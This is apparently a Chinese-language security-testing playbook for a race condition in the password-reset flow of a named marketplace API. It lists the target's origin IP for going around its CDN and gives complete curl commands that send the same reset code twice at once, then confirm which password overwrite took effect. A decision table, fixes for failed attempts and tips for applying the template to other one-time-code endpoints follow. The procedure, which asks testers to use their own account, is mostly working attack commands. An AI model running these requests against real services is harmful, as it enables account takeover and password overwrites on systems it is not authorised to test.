# OnePlace marketplace-api resetCode 单次使用非原子（TOCTOU 竞态）

## 适用面
- 目标：`marketplace-api.oneplace-platform.com`（OnePlace Platform 移动端后端；Spring Boot + X-API-Key 网关 + Hub512 无状态 JWT；Cloudflare 前置，源站 `49.12.147.190`）。
- 通用形态：任何「先校验短码、再单独一步核销」的凭据（resetCode / OTP / 一次性兑换码），只要校验与核销之间不是单事务/单 Lua/带条件的 UPDATE，都可套本模板判定。判据不是 HTTP 码，而是「同码并发两发是否都进入业务写」。

## 前置条件
1. **自有账号** + 可控邮箱（本条用 api.mail.tm 临时信箱，HTTP 取件；不要动受害者邮箱）。
2. 公开移动端网关 Key（内置在移动端、随构建轮换，需现取，勿抄死值）：`X-API-Key: <PUBLIC_APP_API_KEY>`。
3. **源站直连**：`curl --noproxy '*' --resolve marketplace-api.oneplace-platform.com:443:49.12.147.190`。走本机/平台代理会被改写 → 全阴性假结论（本类目标第一大坑）。
4. 投递侧存在**部署级全局计数器**限流（见库内 `oneplace-marketplace-password-reset-global-counter-dos`）。开打前先发一发：必须是 `200 / 212B {"code":"200","reason":"PASSWORD_RESET_CODE_SENT"}`；若是 `429 PASSWORD_RESET_RATE_LIMIT` 就先等窗口恢复，否则后续 400 全是限流噪声。

## Step 0 触发一次真实投递

```bash
H=marketplace-api.oneplace-platform.com
IP=49.12.147.190
curl -sS -k --noproxy '*' --http1.1 --resolve $H:443:$IP \
  -H 'X-API-Key: <PUBLIC_APP_API_KEY>' \
  -H 'Content-Type: application/json' \
  -X POST "https://$H/app/api/v1/auth/request-password-reset" \
  -d '{"email":"<self-owned-probe@example.com>","verificationMethod":"EMAIL","deviceInfo":"artex-probe"}'
```

期望：`HTTP 200 / 212B {"code":"200","reason":"PASSWORD_RESET_CODE_SENT","success":true}`

## Step 1 取真实码（排除伪造码干扰）

自有信箱（示例 api.mail.tm）：`POST https://api.mail.tm/token` 拿 Bearer → `GET /messages` 取最新 id → `GET /messages/{id}` 从正文取 6 位码（本例 `8IGZF7`）。

## Step 2 两路并发提交同一码（关键：Barrier，不是 sleep）

```bash
# A
curl -sS -k --noproxy '*' --http1.1 --resolve $H:443:$IP \
  -H 'X-API-Key: <PUBLIC_APP_API_KEY>' -H 'Content-Type: application/json' \
  -X POST "https://$H/app/api/v1/auth/reset-password" \
  -d '{"resetCode":"<CODE>","newPassword":"<PWD_A>","confirmPassword":"<PWD_A>"}' &

# B（紧邻发出，最好用脚本 Barrier 保证同刻）
curl -sS -k --noproxy '*' --http1.1 --resolve $H:443:$IP \
  -H 'X-API-Key: <PUBLIC_APP_API_KEY>' -H 'Content-Type: application/json' \
  -X POST "https://$H/app/api/v1/auth/reset-password" \
  -d '{"resetCode":"<CODE>","newPassword":"<PWD_B>","confirmPassword":"<PWD_B>"}' &
wait
```

期望（命中）：两发均 `HTTP 200 / 236B PASSWORD_RESET_SUCCESS`。

## Step 3 第三发同码 + 坏码对照（证明码真的被消耗）

```bash
# 同码第三次
... -d '{"resetCode":"<CODE>","newPassword":"<PWD_C>","confirmPassword":"<PWD_C>"}'
# 随机坏码对照
... -d '{"resetCode":"ZZZZZZ","newPassword":"<PWD_C>","confirmPassword":"<PWD_C>"}'
```

两者都应为 `HTTP 400 / 212B {"code":"400","reason":"INVALID_RESET_CODE"}`，且**同长度、同 md5**。若同码第三次仍 200，说明码根本没核销（另一种缺陷：永久有效），需单独记录。

## Step 4 判定哪一次写真的生效

```bash
# 分别用 A / B 新口令登录
curl -sS -k --noproxy '*' --http1.1 --resolve $H:443:$IP \
  -H 'X-API-Key: <PUBLIC_APP_API_KEY>' -H 'Content-Type: application/json' \
  -X POST "https://$H/app/api/v1/auth/login" \
  -d '{"email":"<self-owned-probe@example.com>","password":"<PWD_A>"}'
```

- A → `200 LOGIN_SUCCESS`（本例 accountId=62），B → `400 / 168B INVALID_CREDENTIALS` ⇒ 两写均落库、最终状态为**后完成请求**（last-write-wins），即「验证者可覆盖受害者刚设的口令」。
- 若 A、B **都能**登录 ⇒ 实现是「追加新口令/保留旧口令」型，属于另一种缺陷，需另写判据。
- 若 A、B **都不能**登录 ⇒ 写被回滚/事务冲突，本条不成立。

## 判定表

| 观测 | 含义 |
|---|---|
| 两发同码均 200 PASSWORD_RESET_SUCCESS | 校验→核销非原子（命中） |
| 第二发 400 INVALID_RESET_CODE | 原子核销，未命中（先排除是串行/网络排队导致） |
| 第三次同码 400 且与坏码同形同 md5 | 码已被消耗，第二发 200 是竞态漏过，不是码永久有效 |
| login A 成功 / login B 失败 | 两写落库 + last-write-wins（凭据覆盖面成立） |
| 两发都 429 / 发信被限流 | 限流窗口未恢复，不是产品结论 |

## 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 两发都 400 | 没同刻起跑（sleep/串行抓包）→ 改 threading.Barrier(2)，或换低延迟出口 |
| 全程 429 | 部署级全局计数器，等窗口恢复（实测 >44 分钟） |
| 403 / 代理页 / TLS 异常 | 没直连 → `--noproxy '*'` + `--resolve` 源站 IP |
| 拿不到码 | 邮箱不是同一个 / 邮件延迟 → 先确认 request 回 PASSWORD_RESET_CODE_SENT 再等 5–20s |
| 只有第一发 200 | 目标实现已修复或用条件更新核销；换端点/换版本再试 |

## 影响边界（如实）
- 已实证：单次有效承诺在并发下被突破；两写都落库；后完成者覆盖先完成者的口令；第三次同码被拒（码确已消耗）。
- 未实证：**无码**接管（仍必须持有真实 resetCode），故定 medium 而非 high。
- 同类扩展：把同一模板套到 `/auth/activate`、兑换码核销、优惠券核销等「校验与核销分离」的端点，判据相同。